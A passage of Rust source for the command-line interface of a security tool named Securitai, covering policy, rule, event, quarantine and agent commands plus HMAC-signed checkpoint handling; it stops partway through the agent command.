//! Securitai Security CLI.
//!
//! Commands implemented in this phase are wired to the real engine. Commands for
//! later phases exist so the surface is stable, but print an explicit
//! "not implemented" message and exit with status 3 instead of pretending to
//! work.

use clap::Parser;
use securitai_adapter_network::{collect_connections, DnsProxy, DnsProxyConfig};
mod admin_path;
mod ops;

use securitai_cli_spec::{
    AgentCommand, AgentServiceCommand, ApprovalCommand, BlockGateCommand, Cli, ColorMode, Command,
    DashboardCommand, EventsCommand, FeedbackCommand, LicenseCommand, ModelCommand, NetCommand,
    NexusCommand, PatchCommand, PlaybookCommand, PolicyCommand, PrivilegedCommand, ProxyCommand,
    QuarantineCommand, RulesCommand, SignalCommand, SurfaceCommand, TailFormat, TcpCommand,
    ThrottleArgs, TransactionsCommand, UpdateCommand, ZeroDayCommand,
};
use securitai_core::{time, EngineConfig, SecurityEvent, AI_ONLY_ENV, NO_AI_ENV};
use securitai_dashboard::{load_or_create_token, Dashboard, DashboardConfig};
use securitai_enforcement::{
    apply_hosts_block, is_elevated, platform_capabilities, privilege_status, remove_hosts_block,
    render_hosts_with_blocks, ContainmentPolicy, ContainmentTrigger, QuarantineItem,
    QuarantineStore,
};
use securitai_policy::PolicyDecision;
use securitai_proxy::{Proxy, ProxyConfig, TcpProxy, TcpProxyConfig};
use securitai_rules::{load_rules, Rule};
use securitai_runtime::{SecurityEngine, StatusSnapshot};
use securitai_storage::{
    DecisionCursor, DecisionExplanation, DecisionFilter, LicenseCacheEntry, QuarantinedFileRecord,
    RecentDecision, TransactionFilter, TransactionRecord,
};
use securitai_throttle::{Cidr, Mode, Scope, TcpUnit, ThrottleConfig};
use std::io::{IsTerminal, Write};
use std::path::Path;
use std::process::ExitCode;
use std::sync::Arc;
use std::time::Duration;

pub(crate) const EXIT_OK: u8 = 0;
pub(crate) const EXIT_ERROR: u8 = 1;
#[cfg_attr(target_os = "macos", allow(dead_code))]
const EXIT_NOT_IMPLEMENTED: u8 = 3;

#[tokio::main]
async fn main() -> ExitCode {
    let cli = Cli::parse();
    match run(cli).await {
        Ok(code) => ExitCode::from(code),
        Err(error) => {
            eprintln!("error: {error}");
            ExitCode::from(EXIT_ERROR)
        }
    }
}

async fn run(cli: Cli) -> Result<u8, Box<dyn std::error::Error>> {
    let json = cli.json;
    let db = cli.db.clone();
    let command = cli.command;
    if cli.no_ai {
        std::env::set_var(NO_AI_ENV, "1");
    }
    if cli.ai_only {
        std::env::set_var(AI_ONLY_ENV, "1");
    }
    if let Some(models) = cli.models.clone() {
        std::env::set_var(securitai_ai::MODELS_ENV, models);
    }

    match command {
        Command::Status => {
            let engine = open_engine(db.as_deref())?;
            let status = engine.status()?;
            print_status(&status, json)?;
            Ok(EXIT_OK)
        }
        Command::Scan { path } => {
            let engine = open_engine(db.as_deref())?;
            let result = engine.scan_file(&path)?;
            print_evaluation(&result, json)?;
            Ok(EXIT_OK)
        }
        Command::Events { command } => handle_events(db.as_deref(), command, json).await,
        Command::Rules { command } => handle_rules(db.as_deref(), command, json),
        Command::Policy { command } => match command {
            PolicyCommand::Set { policy, by, second } => {
                let engine = open_engine(db.as_deref())?;
                let raw = std::fs::read_to_string(&policy)?;
                let parsed: securitai_policy::Policy =
                    serde_json::from_str(&raw).map_err(|error| {
                        boxed_error(format!(
                            "invalid policy JSON '{}': {error}",
                            policy.display()
                        ))
                    })?;
                let passphrase = approval_passphrase_from_env()?;
                engine.save_policy_with_approval_and_passphrase(
                    parsed,
                    &by,
                    &second,
                    passphrase.as_deref(),
                )?;
                if json {
                    println!(
                        "{}",
                        serde_json::to_string_pretty(&serde_json::json!({
                            "saved": true,
                            "by": by,
                            "second": second
                        }))?
                    );
                } else {
                    println!("policy saved after two-account approval (+ passphrase factor when configured)");
                }
                Ok(EXIT_OK)
            }
            PolicyCommand::Show => {
                let engine = open_engine(db.as_deref())?;
                let policy = engine
                    .storage()
                    .load_policy(securitai_runtime::DEFAULT_POLICY_ID)?
                    .unwrap_or_default();
                if json {
                    println!("{}", serde_json::to_string_pretty(&policy)?);
                } else {
                    println!("policy      {} v{}", policy.id, policy.version);
                    println!("name        {}", policy.name);
                    println!(
                        "thresholds  allow<={:.0}  log<={:.0}  hold<={:.0}  block>{:.0}",
                        policy.thresholds.allow_max,
                        policy.thresholds.log_max,
                        policy.thresholds.hold_max,
                        policy.thresholds.hold_max
                    );
                    println!(
                        "confidence  allow>={:.2}  block>={:.2}",
                        policy.thresholds.min_confidence_allow,
                        policy.thresholds.min_confidence_block
                    );
                    println!("tier        {}", engine.entitlement().tier());
                    match &policy.block_gate {
                        None => println!("block gate  disabled (not configured)"),
                        Some(gate) => println!(
                            "block gate  {} (min_evidence>={}, risk>={:.1}, confidence>={:.2})",
                            if gate.enabled { "ENABLED" } else { "disabled" },
                            gate.min_evidence,
                            gate.min_risk,
                            gate.min_confidence
                        ),
                    }
                    println!(
                        "advanced    {}",
                        match (
                            &policy.advanced,
                            engine.entitlement().allows_advanced_policy()
                        ) {
                            (None, _) => "not configured".to_string(),
                            (Some(_), true) => "configured and applied".to_string(),
                            (Some(_), false) => "configured but ignored (Premium only)".to_string(),
                        }
                    );
                    println!("\nanalysis-failure fallbacks:");
                    for entry in &policy.analysis_failure {
                        println!(
                            "  {:<20} {}",
                            entry.event_type.as_str(),
                            entry
                                .on_analysis_failure
                                .map(|decision| decision.as_str())
                                .unwrap_or("default")
                        );
                    }
                }
                Ok(EXIT_OK)
            }
            PolicyCommand::Export { target, out } => {
                ops::handle_policy_export(db.as_deref(), &target, out.as_deref(), json)
            }
            PolicyCommand::Diff {
                policy,
                rules,
                limit,
            } => ops::handle_policy_diff(
                db.as_deref(),
                policy.as_deref(),
                rules.as_deref(),
                limit,
                json,
            ),
        },
        Command::Diagnostics => {
            let engine = open_engine(db.as_deref())?;
            let diagnostics = engine.diagnostics()?;
            if json {
                println!("{}", serde_json::to_string_pretty(&diagnostics)?);
            } else {
                println!("integrity        {}", diagnostics.integrity);
                println!(
                    "audit chain      {} entries, {}",
                    diagnostics.audit.entries,
                    if diagnostics.audit.valid {
                        "verified".to_string()
                    } else {
                        format!(
                            "BROKEN at {}",
                            diagnostics.audit.broken_at.clone().unwrap_or_default()
                        )
                    }
                );
                println!("audit head pin   {}", diagnostics.audit.pin.summary());
                println!("schema version   {}", diagnostics.schema_version);
                println!(
                    "queue            {}/{} (dropped {}, high-water {})",
                    diagnostics.queue.depth,
                    diagnostics.queue.capacity,
                    diagnostics.queue.dropped,
                    diagnostics.queue.high_watermark
                );
                println!("dead letters     {}", diagnostics.dead_letters.len());
                println!(
                    "platform         {} {} / engine {}",
                    diagnostics.platform.os,
                    diagnostics.platform.arch,
                    diagnostics.platform.engine_version
                );
                println!("redacted keys    {}", diagnostics.redaction_keys.join(", "));
                println!("\nnot implemented in this phase:");
                for item in &diagnostics.unavailable_capabilities {
                    println!("  - {item}");
                }
                println!("\nnotes:");
                for note in &diagnostics.notes {
                    println!("  - {note}");
                }
            }
            Ok(EXIT_OK)
        }
        Command::Zeroday { command } => handle_zeroday(db.as_deref(), command, json),
        Command::Surface { command } => handle_surface(db.as_deref(), command, json),
        Command::Patch { command } => handle_patch(db.as_deref(), command, json),
        Command::Sbom { out } => handle_sbom(out.as_deref(), json),
        Command::SetAdminPath {
            os,
            host,
            user,
            identity,
            port,
            dry_run,
        } => admin_path::handle(
            admin_path::Request {
                os,
                host,
                user,
                identity: identity.map(|path| path.display().to_string()),
                port,
                dry_run,
            },
            json,
        ),
        Command::Privileged { command } => handle_privileged(db.as_deref(), command, json),
        Command::Decision { command } => ops::handle_decision(db.as_deref(), command, json),
        Command::Bench { command } => ops::handle_bench(db.as_deref(), command, json),
        Command::Contain { command } => ops::handle_contain(db.as_deref(), command, json),
        Command::Fleet { command } => ops::handle_fleet(db.as_deref(), command, json),
        Command::Incidents { limit, command } => {
            ops::handle_incidents(db.as_deref(), command, limit, json)
        }
        Command::Quarantine { command } => handle_quarantine(db.as_deref(), command, json),
        Command::Agent { command } => handle_agent(db.as_deref(), command, json).await,
        Command::Model { command } => handle_model(db.as_deref(), command, json),
        Command::License { command } => handle_license(db.as_deref(), command, json),
        Command::Transactions { command } => handle_transactions(db.as_deref(), command, json),
        Command::Nexus { command } => handle_nexus(command, json),
        Command::Proxy { command } => handle_proxy(db.as_deref(), command, json).await,
        Command::Tcp { command } => handle_tcp(db.as_deref(), command, json).await,
        Command::Throttle { command } => ops::handle_throttle(db.as_deref(), command, json),
        Command::Net { command } => handle_net(db.as_deref(), command, json).await,
        Command::Update { command } => handle_update(command, json),
        Command::Dashboard { command } => handle_dashboard(db.as_deref(), command, json).await,
    }
}

pub(crate) fn open_engine(db: Option<&Path>) -> Result<SecurityEngine, Box<dyn std::error::Error>> {
    open_engine_with(db, None, false)
}

/// Read-only storage access for explain/doctor: opening the engine would append
/// an `engine.start` audit entry just to inspect the database.
pub(crate) fn open_storage(
    db: Option<&Path>,
) -> Result<securitai_storage::Storage, Box<dyn std::error::Error>> {
    let mut config = EngineConfig::resolve_default();
    if let Some(path) = db {
        config.database_path = path.to_path_buf();
    }
    Ok(securitai_storage::Storage::open(config.database_path)?)
}

/// Opens the engine, optionally with an explicitly granted tier. The override
/// exists for development and evaluation only: no licence is verified, so it is
/// never reachable without an explicit flag on the command line.
fn open_engine_with(
    db: Option<&Path>,
    entitlement: Option<Arc<dyn securitai_policy::Entitlement>>,
    adaptive_hold: bool,
) -> Result<SecurityEngine, Box<dyn std::error::Error>> {
    let mut config = EngineConfig::resolve_default();
    config.adaptive_hold = adaptive_hold;
    if let Some(path) = db {
        config.database_path = path.to_path_buf();
        if let Some(parent) = path.parent() {
            if !parent.as_os_str().is_empty() {
                config.data_dir = parent.to_path_buf();
            }
        }
    }
    Ok(match entitlement {
        Some(entitlement) => SecurityEngine::bootstrap_with_entitlement(config, entitlement)?,
        None => SecurityEngine::bootstrap(config)?,
    })
}

async fn handle_events(
    db: Option<&Path>,
    command: EventsCommand,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    match command {
        EventsCommand::List { limit } => {
            let engine = open_engine(db)?;
            let detections = engine.storage().list_detections(limit)?;
            let events = engine.storage().list_events(limit)?;
            if json {
                let payload = serde_json::json!({
                    "events": events.iter().map(|stored| &stored.event).collect::<Vec<_>>(),
                    "detections": detections,
                });
                println!("{}", serde_json::to_string_pretty(&payload)?);
            } else if detections.is_empty() {
                println!("no events recorded yet");
            } else {
                for detection in &detections {
                    println!(
                        "{}  {:<14} {:<9} risk {:>5.1}  {}",
                        time::format_rfc3339_millis(detection.decided_at),
                        detection.decision.as_str(),
                        detection.analysis_status.as_str(),
                        detection.risk_score,
                        detection.reason
                    );
                }
            }
            Ok(EXIT_OK)
        }
        EventsCommand::Ingest { file } => {
            let raw = std::fs::read_to_string(&file)?;
            let events = parse_events(&raw)?;
            let engine = open_engine(db)?;
            let summary = engine.ingest_batch(events).await;
            if json {
                println!("{}", serde_json::to_string_pretty(&summary)?);
            } else {
                println!(
                    "submitted {}  accepted {}  duplicates {}  rejected {}  queue_full {}",
                    summary.submitted,
                    summary.accepted,
                    summary.duplicates,
                    summary.rejected,
                    summary.queue_full
                );
                for reason in &summary.rejections {
                    println!("rejected: {reason}");
                }
                println!("processed {}  failed {}", summary.processed, summary.failed);
                println!(
                    "note: observe mode — decisions are recorded in the database, not enforced"
                );
            }
            Ok(EXIT_OK)
        }
        EventsCommand::Export { output } => {
            let engine = open_engine(db)?;
            let summary = engine.storage().export_json(&output)?;
            if json {
                println!("{}", serde_json::to_string_pretty(&summary)?);
            } else {
                println!(
                    "exported {} events, {} detections, {} audit entries to {}",
                    summary.events,
                    summary.detections,
                    summary.audit_logs,
                    summary.path.display()
                );
            }
            Ok(EXIT_OK)
        }
        EventsCommand::Prune { days } => {
            let engine = open_engine(db)?;
            let removed = engine.storage().purge_older_than(days)?;
            engine.storage().append_audit(
                "cli",
                "events.prune",
                None,
                "success",
                Some(&format!("days={days}; removed={removed}")),
            )?;
            if json {
                println!(
                    "{}",
                    serde_json::json!({ "removed": removed, "days": days })
                );
            } else {
                println!("removed {removed} event(s) older than {days} day(s)");
            }
            Ok(EXIT_OK)
        }
    }
}

fn handle_rules(
    db: Option<&Path>,
    command: RulesCommand,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    match command {
        RulesCommand::List => {
            let engine = open_engine(db)?;
            let rules = engine.storage().list_rules()?;
            if json {
                println!("{}", serde_json::to_string_pretty(&rules)?);
            } else {
                for rule in &rules {
                    println!(
                        "{} {:<10} prio {:<4} risk {:<3} {:<10} {}",
                        if rule.enabled { "on " } else { "off" },
                        rule.action.as_str(),
                        rule.priority,
                        rule.risk_score,
                        rule.event_types
                            .iter()
                            .map(|event_type| event_type.as_str())
                            .collect::<Vec<_>>()
                            .join(","),
                        rule.id
                    );
                }
                println!("\n{} rule(s)", rules.len());
            }
            Ok(EXIT_OK)
        }
        RulesCommand::Conflicts => {
            let engine = open_engine(db)?;
            let rules = engine.storage().list_rules()?;
            let set = securitai_rules::RuleSet::new(rules)?;
            let conflicts = set.conflicts();
            if json {
                println!("{}", serde_json::to_string_pretty(&conflicts)?);
            } else if conflicts.is_empty() {
                println!("no conflicting rules detected");
            } else {
                for conflict in &conflicts {
                    println!(
                        "{} <-> {}: {} ({})",
                        conflict.left_rule,
                        conflict.right_rule,
                        conflict.reason,
                        "shared event types"
                    );
                }
            }
            Ok(EXIT_OK)
        }
        RulesCommand::Install { file } => {
            let raw = std::fs::read_to_string(&file)?;
            let rules: Vec<Rule> = load_rules(&raw)?;
            let engine = open_engine(db)?;
            let mut installed = Vec::new();
            for rule in rules {
                installed.push(engine.install_rule(rule)?.id);
            }
            if json {
                println!("{}", serde_json::json!({ "installed": installed }));
            } else {
                println!("installed {} rule(s):", installed.len());
                for id in installed {
                    println!("  {id}");
                }
            }
            Ok(EXIT_OK)
        }
        RulesCommand::Enable { id } => {
            let engine = open_engine(db)?;
            engine.set_rule_enabled(&id, true)?;
            println!("rule '{id}' enabled");
            Ok(EXIT_OK)
        }
        RulesCommand::Disable { id } => {
            let engine = open_engine(db)?;
            engine.set_rule_enabled(&id, false)?;
            println!("rule '{id}' disabled");
            Ok(EXIT_OK)
        }
        RulesCommand::Test { event } => {
            let raw = std::fs::read_to_string(&event)?;
            let event: SecurityEvent = serde_json::from_str(&raw)?;
            let engine = open_engine(db)?;
            let rules = securitai_rules::RuleSet::new(engine.storage().list_rules()?)?;
            let evaluation = rules.evaluate(&event);
            Ok(print_rule_test(&event, &evaluation, json))
        }
    }
}

pub(crate) fn boxed_error(message: impl Into<String>) -> Box<dyn std::error::Error> {
    Box::new(std::io::Error::other(message.into()))
}

fn normalize_protocols(values: &[String]) -> Result<Vec<String>, Box<dyn std::error::Error>> {
    let mut out = Vec::new();
    for value in values {
        let protocol = value.trim().to_ascii_uppercase();
        if !["HTTP", "TCP", "DNS", "SMB", "OTHER"].contains(&protocol.as_str()) {
            return Err(boxed_error(format!(
                "unknown protocol '{value}'; use HTTP, TCP, DNS, SMB or OTHER"
            )));
        }
        if !out.contains(&protocol) {
            out.push(protocol);
        }
    }
    Ok(out)
}

fn normalize_decisions(values: &[String]) -> Result<Vec<String>, Box<dyn std::error::Error>> {
    let mut out = Vec::new();
    for value in values {
        let decision = value.trim().to_ascii_lowercase();
        let mapped = match decision.as_str() {
            "allow" => vec!["allow", "allow_and_log"],
            "allow_and_log" => vec!["allow_and_log"],
            "hold" => vec!["hold"],
            "block" => vec!["block"],
            _ => {
                return Err(boxed_error(format!(
                    "unknown decision '{value}'; use allow, allow_and_log, hold or block"
                )))
            }
        };
        for decision in mapped {
            if !out.iter().any(|existing| existing == decision) {
                out.push(decision.to_string());
            }
        }
    }
    Ok(out)
}

#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(deny_unknown_fields)]
struct TailCheckpoint {
    version: u32,
    cursor: DecisionCursor,
    #[serde(default)]
    protocols: Vec<String>,
    #[serde(default)]
    decisions: Vec<String>,
    /// Cursor this checkpoint replaced, used for monotonicity.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    previous_cursor: Option<DecisionCursor>,
    /// HMAC of this checkpoint, set by version 2 writes.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    mac: Option<String>,
    /// MAC of the checkpoint this one replaced, if any.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    previous: Option<String>,
}

fn sidecar_path(path: &Path, suffix: &str) -> std::path::PathBuf {
    let mut name = path.as_os_str().to_os_string();
    name.push(suffix);
    std::path::PathBuf::from(name)
}

pub(crate) fn write_private_file(
    path: &Path,
    contents: &str,
) -> Result<(), Box<dyn std::error::Error>> {
    if let Some(parent) = path.parent() {
        if !parent.as_os_str().is_empty() {
            std::fs::create_dir_all(parent)?;
        }
    }
    let mut temp_name = path.as_os_str().to_os_string();
    temp_name.push(format!(".tmp-{}", std::process::id()));
    let temp = std::path::PathBuf::from(temp_name);
    std::fs::write(&temp, contents)?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&temp, std::fs::Permissions::from_mode(0o600))?;
    }
    std::fs::rename(&temp, path)?;
    Ok(())
}

fn hex_encode(bytes: &[u8]) -> String {
    use std::fmt::Write;

    let mut out = String::with_capacity(bytes.len() * 2);
    for byte in bytes {
        let _ = write!(out, "{byte:02x}");
    }
    out
}

pub(crate) fn hmac_sha256(key: &[u8], message: &[u8]) -> String {
    use sha2::{Digest, Sha256};

    let mut key_block = [0u8; 64];
    if key.len() > key_block.len() {
        key_block[..32].copy_from_slice(&Sha256::digest(key));
    } else {
        key_block[..key.len()].copy_from_slice(key);
    }
    let mut inner = Sha256::new();
    for byte in key_block {
        inner.update([byte ^ 0x36]);
    }
    inner.update(message);
    let inner = inner.finalize();
    let mut outer = Sha256::new();
    for byte in key_block {
        outer.update([byte ^ 0x5c]);
    }
    outer.update(inner);
    hex_encode(&outer.finalize())
}

fn load_checkpoint_key(path: &Path, create: bool) -> Result<String, Box<dyn std::error::Error>> {
    let key_path = sidecar_path(path, ".key");
    if key_path.exists() {
        let key = std::fs::read_to_string(&key_path)?;
        let key = key.trim();
        if key.len() != 64 || !key.bytes().all(|byte| byte.is_ascii_hexdigit()) {
            return Err(boxed_error(format!(
                "checkpoint key {} must contain 64 hex characters",
                key_path.display()
            )));
        }
        return Ok(key.to_string());
    }
    if !create {
        return Err(boxed_error(format!(
            "checkpoint {} is signed but its key {} is missing; restore the key or use a new checkpoint",
            path.display(),
            key_path.display()
        )));
    }
    let key = format!(
        "{}{}",
        uuid::Uuid::new_v4().simple(),
        uuid::Uuid::new_v4().simple()
    );
    write_private_file(&key_path, &format!("{key}\n"))?;
    Ok(key)
}

fn checkpoint_mac(checkpoint: &TailCheckpoint, key: &str) -> String {
    let message = format!(
        "2|{}|{}|{}|{}|{}|{}",
        checkpoint.cursor.decided_at,
        checkpoint.cursor.rowid,
        checkpoint.protocols.join(","),
        checkpoint.decisions.join(","),
        checkpoint
            .previous_cursor
            .map(|cursor| cursor.to_string())
            .unwrap_or_else(|| "-".to_string()),
        checkpoint.previous.as_deref().unwrap_or("-")
    );
    hmac_sha256(key.as_bytes(), message.as_bytes())
}

fn read_checkpoint(path: &Path) -> Result<Option<TailCheckpoint>, Box<dyn std::error::Error>> {
    if !path.exists() {
        return Ok(None);
    }
    let raw = std::fs::read_to_string(path)?;
    let raw = raw.trim();
    if raw.is_empty() {
        return Err(boxed_error(format!(
            "checkpoint {} is empty; remove it to start from the latest decisions",
            path.display()
        )));
    }
    match serde_json::from_str::<TailCheckpoint>(raw) {
        Ok(checkpoint) => match checkpoint.version {
            // Version 1 added filter metadata but had no keyed integrity.
            1 => Ok(Some(checkpoint)),
            2 => {
                let key = load_checkpoint_key(path, false)?;
                let expected = checkpoint_mac(&checkpoint, &key);
                if checkpoint.mac.as_deref() != Some(expected.as_str()) {
                    return Err(boxed_error(format!(
                        "checkpoint {} failed its HMAC; the cursor or filter was edited",
                        path.display()
                    )));
                }
                if let Some(previous) = checkpoint.previous_cursor {
                    let cursor = checkpoint.cursor;
                    if (cursor.decided_at, cursor.rowid) < (previous.decided_at, previous.rowid) {
                        return Err(boxed_error(format!(
                            "checkpoint {} moved backwards from {previous} to {cursor}",
                            path.display()
                        )));
                    }
                }
                Ok(Some(checkpoint))
            }
            other => Err(boxed_error(format!(
                "checkpoint {} has unsupported version {other}",
                path.display()
            ))),
        },
        Err(json_error) => match raw.parse::<DecisionCursor>() {
            // Checkpoints written before filter metadata existed. They are safe
            // only when the current filter is also unfiltered.
            Ok(cursor) => Ok(Some(TailCheckpoint {
                version: 0,
                cursor,
                protocols: Vec::new(),
                decisions: Vec::new(),
                previous_cursor: None,
                mac: None,
                previous: None,
            })),
            Err(cursor_error) => Err(boxed_error(format!(
                "invalid checkpoint {}: not JSON ({json_error}) and not a cursor ({cursor_error})",
                path.display()
            ))),
        },
    }
}

fn write_checkpoint(
    path: &Path,
    checkpoint: &TailCheckpoint,
) -> Result<TailCheckpoint, Box<dyn std::error::Error>> {
    let key = load_checkpoint_key(path, true)?;
    let mut signed = checkpoint.clone();
    signed.version = 2;
    signed.mac = None;
    let mac = checkpoint_mac(&signed, &key);
    signed.mac = Some(mac);
    write_private_file(path, &format!("{}\n", serde_json::to_string(&signed)?))?;
    Ok(signed)
}

/// An empty scope means every protocol or decision. A checkpoint may keep a
/// broader scope than the current filter, but must not miss values the current
/// filter asks for.
fn filter_scope_covers(scope: &[String], requested: &[String]) -> bool {
    scope.is_empty()
        || (!requested.is_empty() && requested.iter().all(|value| scope.contains(value)))
}

fn lock_checkpoint(path: &Path) -> Result<std::fs::File, Box<dyn std::error::Error>> {
    use fs2::FileExt;

    let lock_path = sidecar_path(path, ".lock");
    if let Some(parent) = lock_path.parent() {
        if !parent.as_os_str().is_empty() {
            std::fs::create_dir_all(parent)?;
        }
    }
    let lock = std::fs::File::options()
        .read(true)
        .write(true)
        .create(true)
        .truncate(false)
        .open(&lock_path)?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        lock.set_permissions(std::fs::Permissions::from_mode(0o600))?;
    }
    lock.try_lock_exclusive().map_err(|error| {
        boxed_error(format!(
            "checkpoint {} is already in use: {error}",
            path.display()
        ))
    })?;
    Ok(lock)
}

fn file_age_ms(path: &Path) -> Option<u64> {
    let modified = std::fs::metadata(path).ok()?.modified().ok()?;
    modified.elapsed().ok().map(|age| age.as_millis() as u64)
}

fn handle_quarantine(
    db: Option<&Path>,
    command: QuarantineCommand,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    let engine = open_engine(db)?;
    let store = QuarantineStore::open(engine.config().data_dir.join("quarantine"))?;

    match command {
        QuarantineCommand::List { limit } => {
            let items = engine.storage().list_quarantined_files(limit)?;
            if json {
                println!("{}", serde_json::to_string_pretty(&items)?);
            } else if items.is_empty() {
                println!("nothing is quarantined");
            } else {
                for item in &items {
                    println!(
                        "{}  {}  {}{}",
                        item.quarantine_id,
                        time::format_rfc3339_millis(item.quarantined_at),
                        item.original_path,
                        if item.restored_at.is_some() {
                            "  [restored]"
                        } else {
                            ""
                        }
                    );
                }
            }
            Ok(EXIT_OK)
        }
        QuarantineCommand::Add {
            path,
            remove_original,
            reason,
        } => {
            let item = store.quarantine(&path, reason.clone(), remove_original)?;
            engine.storage().insert_quarantine(&QuarantinedFileRecord {
                quarantine_id: item.quarantine_id.clone(),
                original_path: item.original_path.clone(),
                stored_path: item.stored_path.clone(),
                sha256: item.sha256.clone(),
                size_bytes: item.size_bytes,
                reason: item.reason.clone(),
                quarantined_at: item.quarantined_at,
                restored_at: None,
            })?;
            engine.storage().append_audit(
                "cli",
                "quarantine.add",
                Some(&item.quarantine_id),
                "success",
                Some(&format!(
                    "path={}; sha256={}; removed_original={remove_original}",
                    item.original_path, item.sha256
                )),
            )?;
            if json {
                println!("{}", serde_json::to_string_pretty(&item)?);
            } else {
                println!("quarantined {}", item.original_path);
                println!("id          {}", item.quarantine_id);
                println!("stored at   {}", item.stored_path);
                println!("sha256      {}", item.sha256);
                println!(
                    "original    {}",
                    if remove_original {
                        "removed (verified copy)"
                    } else {
                        "kept"
                    }
                );
            }
            Ok(EXIT_OK)
        }
        QuarantineCommand::Restore { id, target } => {
            let record = engine
                .storage()
                .quarantined_file(&id)?
                .ok_or_else(|| boxed_error(format!("unknown quarantine id '{id}'")))?;
            let item = QuarantineItem {
                quarantine_id: record.quarantine_id.clone(),
                original_path: record.original_path.clone(),
                stored_path: record.stored_path.clone(),
                sha256: record.sha256.clone(),
                size_bytes: record.size_bytes,
                reason: record.reason.clone(),
                quarantined_at: record.quarantined_at,
                restored_at: record.restored_at,
            };
            let destination = store.restore(&item, target.as_deref())?;
            engine
                .storage()
                .mark_quarantine_restored(&id, time::now_millis())?;
            engine.storage().append_audit(
                "cli",
                "quarantine.restore",
                Some(&id),
                "success",
                Some(&format!("restored_to={}", destination.display())),
            )?;
            if json {
                println!(
                    "{}",
                    serde_json::json!({ "restored_to": destination.display().to_string() })
                );
            } else {
                println!("restored to {}", destination.display());
            }
            Ok(EXIT_OK)
        }
        QuarantineCommand::Delete { id } => {
            let record = engine
                .storage()
                .quarantined_file(&id)?
                .ok_or_else(|| boxed_error(format!("unknown quarantine id '{id}'")))?;
            let item = QuarantineItem {
                quarantine_id: record.quarantine_id.clone(),
                original_path: record.original_path.clone(),
                stored_path: record.stored_path.clone(),
                sha256: record.sha256.clone(),
                size_bytes: record.size_bytes,
                reason: record.reason.clone(),
                quarantined_at: record.quarantined_at,
                restored_at: record.restored_at,
            };
            store.delete(&item)?;
            engine.storage().delete_quarantine_row(&id)?;
            engine.storage().append_audit(
                "cli",
                "quarantine.delete",
                Some(&id),
                "success",
                None,
            )?;
            if json {
                println!("{}", serde_json::json!({ "deleted": id }));
            } else {
                println!("deleted stored copy of {}", record.original_path);
            }
            Ok(EXIT_OK)
        }
    }
}

async fn handle_agent(
    db: Option<&Path>,
    command: AgentCommand,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    match command {
        AgentCommand::Run {
            watch,
            process_poll_ms,
            duration,
            max_events,
            no_processes,
            contain,
            contain_policy,
            contain_dry_run,
            contain_remove_original,
            contain_paths,
            contain_extensions,
            contain_max_size_mb,
            contain_on_hold,
            contain_ttl_hours,
            contain_repeats,
            contain_repeat_window,
        } => {
            let engine = Arc::new(open_engine(db)?);
            let capabilities = platform_capabilities();
            let containment = match contain_policy {
                Some(path) => {
                    let raw = std::fs::read_to_string(&path)
                        .map_err(|error| format!("cannot read {}: {error}", path.display()))?;
                    let policy: ContainmentPolicy = serde_json::from_str(&raw)
                        .map_err(|error| format!("invalid {}: {error}", path.display()))?;
                    if !policy.enabled {
                        eprintln!(
                            "securitai: {} has \"enabled\": false; no file will be contained",
                            path.display()
                        );
                    }
                    Some(policy)
                }
                None => contain.then(|| ContainmentPolicy {
                    enabled: true,
                    dry_run: contain_dry_run,
                    preserve_original: !contain_remove_original,
                    paths: contain_paths.clone(),
                    max_size_bytes: contain_max_size_mb.saturating_mul(1024 * 1024),
                    trigger: if contain_on_hold {
                        ContainmentTrigger::Hold
                    } else {
                        ContainmentTrigger::Block
                    },
                    ttl_hours: contain_ttl_hours,
                    repeat_executions: contain_repeats,
                    repeat_window_secs: contain_repeat_window,
                    extensions: contain_extensions
                        .iter()
                        .map(|extension| {
                            extension
                                .trim()
                                .trim_start_matches('.')
                                .to_ascii_lowercase()
                        })
                        .collect(),
                }),
            };
            if !json {
                println!("securitai agent — observe mode (no OS enforcement)");
                println!("database    {}", engine.config().database_path.display());
                println!(
                    "quarantine  {}",
                    engine.config().data_dir.join("quarantine").display()
                );
                println!(
                    "blocking    unavailable: {}",
                    capabilities
                        .notes
                        .first()
                        .map(String::as_str)
                        .unwrap_or("n/a")
                );
                println!(
                    "watching    {}",
                    if watch.is_empty() {
                        "default user folders".to_string()
                    } else {
                        watch
                            .iter()
                            .map(|path| path.display().to_string())
                            .collect::<Vec<_>>()
                            .join(", ")
                    }
                );
                println!("policy      decisions are recorded, not enforced");
                match containment.as_ref() {
                    Some(policy) if policy.dry_run => {
                        println!("containment dry run: would copy flagged files, nothing is moved")
                    }
                    Some(policy) => println!(
                        "containment on: {}block decisions, original {}",
                        if policy.trigger == ContainmentTrigger::Hold {
                            "hold and "
                        } else {
                            ""
                        },
                        if policy.preserve_original {
                            "kept"
                        } else {
                            "removed after a verified copy"
                        }
                    ),
                    None => println!("containment off: decisions are only recorded"),
                }
                if let Some(policy) = containment.as_ref() {
                    if policy.repeat_executions > 0 {
                        println!(
                            "repeat watch: {} run(s) in {}s (copied, not blocked)",
                            policy.repeat_executions, policy.repeat_window_secs
                        );
                    }
                }
                println!();
            }

            let options = securitai_agent_platform::AgentOptions {
                watch_paths: watch,
                process_poll: Duration::from_millis(process_poll_ms.max(200)),
                duration: if duration == 0 {
                    None
                } else {
                    Some(Duration::from_secs(duration))
                },
                max_events,
                observe_processes: !no_processes,
                containment,
            };

            #[cfg(target_os = "macos")]
            let summary = securitai_agent_macos::run(engine.clone(), options, |result| {
                if !json {
                    println!(
                        "{}  {:<14} risk {:>5.1}  {}",
                        time::format_rfc3339_millis(result.event.timestamp),
                        result.decision().as_str(),
                        result.assessment.risk_score,
                        result.event.summary()
                    );
                }
            })
            .await;
            #[cfg(target_os = "linux")]
            let summary = securitai_agent_linux::run(engine.clone(), options, |result| {
                if !json {
                    println!(
                        "{}  {:<14} risk {:>5.1}  {}",
                        time::format_rfc3339_millis(result.event.timestamp),
                        result.decision().as_str(),
                        result.assessment.risk_score,
                        result.event.summary()
                    );
                }
            })
            .await;
            #[cfg(target_os = "windows")]
